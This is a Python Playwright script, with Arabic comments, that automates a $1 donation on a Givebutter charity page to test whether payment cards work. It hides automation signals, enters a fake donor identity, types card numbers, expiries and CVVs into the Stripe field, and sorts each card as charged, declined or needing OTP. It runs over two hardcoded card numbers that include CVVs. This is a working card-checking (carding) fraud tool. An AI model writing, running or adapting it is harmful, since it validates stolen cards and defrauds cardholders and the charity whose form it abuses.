import asyncio
import json
import random
import sys
import uuid
from playwright.async_api import async_playwright

sys.stdout.reconfigure(line_buffering=True)

async def check_givebutter(card_input):
    parts = card_input.replace("/", "|").split("|")
    if len(parts) < 4:
        return {"status": "ERROR", "message": "Invalid Format"}

    cc, mm, yy, cvv = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
    if len(yy) == 2:
        yy = "20" + yy

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(headless=True, args=[
            "--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage",
            "--disable-blink-features=AutomationControlled"
        ])
        ctx = await browser.new_context(
            user_agent="Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
            viewport={"width": 412, "height": 915},
            locale="en-US",
            is_mobile=True,
            has_touch=True
        )
        await ctx.add_init_script("Object.defineProperty(navigator, 'webdriver', {get: () => undefined});")
        page = await ctx.new_page()

        response_data = {"status": None, "body": None}
        response_event = asyncio.Event()

        async def handle_response(response):
            if "campaign-api/flow/donate" in response.url and response.request.method == "POST":
                response_data["status"] = response.status
                try:
                    response_data["body"] = await response.text()
                except:
                    pass
                response_event.set()

        page.on("response", handle_response)

        try:
            print("[*] Opening Givebutter page...", flush=True)
            await page.goto("https://givebutter.com/embed/c/mfspdx", wait_until="networkidle", timeout=60000)

            target_frame = None
            for _ in range(40):
                for f in page.frames:
                    if "givebutter.com" in (f.url or "") and "embed" in (f.url or ""):
                        target_frame = f
                        break
                if target_frame:
                    break
                await page.wait_for_timeout(500)

            if not target_frame:
                return {"status": "ERROR", "message": "Givebutter iframe not found"}

            print("[+] Givebutter iframe loaded", flush=True)
            await page.wait_for_timeout(3000)

            # ============================================================
            # الخطوة 1: المبلغ
            # ============================================================
            print("[*] Step 1: Setting amount to 1...", flush=True)
            try:
                amount_input = target_frame.locator('input#amountOtherInput').first
                if await amount_input.count() > 0:
                    await amount_input.click()
                    await amount_input.fill("")
                    await amount_input.type("1", delay=50)
                    print("[+] Amount set to 1", flush=True)
                else:
                    return {"status": "ERROR", "message": "amountOtherInput not found"}
            except Exception as e:
                return {"status": "ERROR", "message": f"Amount error: {e}"}

            await page.wait_for_timeout(1000)

            # الضغط على Continue للانتقال للخطوة 2
            print("[*] Clicking Continue to go to Step 2...", flush=True)
            try:
                btn = target_frame.locator('button[type="submit"]:has-text("Continue")').first
                if await btn.count() > 0 and await btn.is_visible():
                    await btn.click(timeout=5000)
                    print("[+] Continue (Step 1) clicked", flush=True)
                    await page.wait_for_timeout(3000)
            except Exception as e:
                print(f"[!] Continue Step 1 error: {e}", flush=True)

            # ============================================================
            # الخطوة 2: البيانات الإضافية
            # ============================================================
            print("[*] Step 2: Filling personal info...", flush=True)
            await page.wait_for_timeout(2000)

            # ملء الحقول
            for field, value in [
                ('input[name="first_name"]', "Wafa"),
                ('input[name="last_name"]', "Bro"),
                ('input[name="email"]', f"wafa{random.randint(1000, 9999)}@gmail.com"),
                ('input[name="address_1"]', "W232N2950 Roundy Cir E"),
                ('input[name="city"]', "Pewaukee"),
                ('input[name="zipcode"]', "53072"),
            ]:
                try:
                    el = target_frame.locator(field).first
                    if await el.count() > 0 and await el.is_visible():
                        await el.click()
                        await el.fill("")
                        await el.type(value, delay=30)
                        print(f"[+] Filled {field}", flush=True)
                except Exception as e:
                    print(f"[!] Fill {field} error: {e}", flush=True)

            # الولاية
            try:
                state_sel = target_frame.locator('select[name="state"]').first
                if await state_sel.count() > 0:
                    await state_sel.select_option("WI")
                    print("[+] Selected state WI", flush=True)
            except Exception:
                pass

            await page.wait_for_timeout(1000)

            # الضغط على Continue للانتقال للخطوة 3
            print("[*] Clicking Continue to go to Step 3...", flush=True)
            try:
                btn = target_frame.locator('button[type="submit"]:has-text("Continue")').first
                if await btn.count() > 0 and await btn.is_visible():
                    await btn.click(timeout=5000)
                    print("[+] Continue (Step 2) clicked", flush=True)
                    await page.wait_for_timeout(3000)
            except Exception as e:
                print(f"[!] Continue Step 2 error: {e}", flush=True)

            # ============================================================
            # الخطوة 3: الكارت (Stripe iframe)
            # ============================================================
            print("[*] Step 3: Looking for Stripe iframe...", flush=True)
            card_frame = None
            for _ in range(30):
                for f in page.frames:
                    if "js.stripe.com" in (f.url or "") and "elements-inner-payment" in (f.url or ""):
                        card_frame = f
                        break
                if card_frame:
                    break
                await page.wait_for_timeout(1000)

            if not card_frame:
                return {"status": "ERROR", "message": "Stripe iframe not found"}

            print("[+] Stripe iframe loaded", flush=True)
            await page.wait_for_timeout(2000)

            async def type_card(selectors, value):
                for sel in selectors:
                    try:
                        loc = card_frame.locator(sel).first
                        if await loc.count() > 0:
                            await loc.click()
                            await page.keyboard.type(value, delay=100)
                            await page.keyboard.press("Tab")
                            await page.wait_for_timeout(500)
                            return True
                    except Exception:
                        continue
                return False

            print("[*] Typing card details...", flush=True)
            await type_card(['input[name="cardnumber"]', 'input[name="number"]', 'input[autocomplete="cc-number"]'], cc)
            await type_card(['input[name="exp-date"]', 'input[name="expiry"]', 'input[autocomplete="cc-exp"]'], f"{mm}/{yy[-2:]}")
            await type_card(['input[name="cvc"]', 'input[autocomplete="cc-csc"]'], cvv)

            await page.wait_for_timeout(2000)

            # الضغط على Pay/Donate النهائي
            print("[*] Clicking Pay button...", flush=True)
            for btn_text in ["Pay", "Donate", "Give", "Submit"]:
                try:
                    btn = target_frame.locator(f'button:has-text("{btn_text}")').last
                    if await btn.count() > 0 and await btn.is_visible():
                        await btn.click(timeout=5000)
                        print(f"[+] {btn_text} clicked", flush=True)
                        break
                except Exception:
                    pass

            # ============================================================
            # استنى الـ Response
            # ============================================================
            print("[*] Waiting for response...", flush=True)
            try:
                await asyncio.wait_for(response_event.wait(), timeout=60)
            except asyncio.TimeoutError:
                return {"status": "ERROR", "message": "Response timeout"}

            print(f"[+] Response: {response_data['body'][:300]}", flush=True)

            try:
                res_json = json.loads(response_data["body"])

                if "errors" in res_json and res_json["errors"]:
                    if isinstance(res_json["errors"], dict):
                        err_msg = list(res_json["errors"].values())[0]
                        if isinstance(err_msg, list):
                            err_msg = err_msg[0]
                    else:
                        err_msg = str(res_json["errors"][0])
                    return {"status": "DECLINED", "message": str(err_msg)}

                session_data = res_json.get("session", {}).get("data", {})

                if session_data.get("requires_action"):
                    return {"status": "OTP_REQUIRED", "message": "3DS/OTP Required"}

                success_data = session_data.get("success_data") or res_json.get("success_data")
                if success_data and success_data.get("charged", 0) > 0:
                    return {
                        "status": "CHARGED",
                        "message": f"Charged ${success_data.get('charged')} | ID: {success_data.get('id')}"
                    }

                return {"status": "DECLINED", "message": "Unknown decline"}

            except json.JSONDecodeError:
                return {"status": "ERROR", "message": f"Invalid JSON: {response_data['body'][:100]}"}

        except Exception as e:
            return {"status": "ERROR", "message": f"Exception: {str(e)[:150]}"}
        finally:
            await browser.close()


async def main():
    cards = [
        "4194997006354661|12|26|176",
        "4141700004947146|03|2027|689"
    ]

    for card in cards:
        print(f"\n{'=' * 60}", flush=True)
        print(f"[*] Checking: {card}", flush=True)
        print(f"{'=' * 60}", flush=True)
        result = await check_givebutter(card)
        print(f"[+] Result: {result}", flush=True)


if __name__ == "__main__":
    asyncio.run(main())
